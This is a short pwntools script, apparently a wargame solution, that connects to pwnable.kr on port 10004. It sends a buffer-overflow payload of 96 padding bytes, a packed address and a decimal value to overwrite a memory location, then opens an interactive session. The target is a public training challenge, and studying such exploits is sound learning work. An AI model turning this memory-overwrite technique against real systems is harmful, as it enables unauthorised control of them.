from pwn import *

p = remote('pwnable.kr', 10004)
p.sendline(b'A'*96 + p32(0x804c014) + b'134517401')
p.interactive()
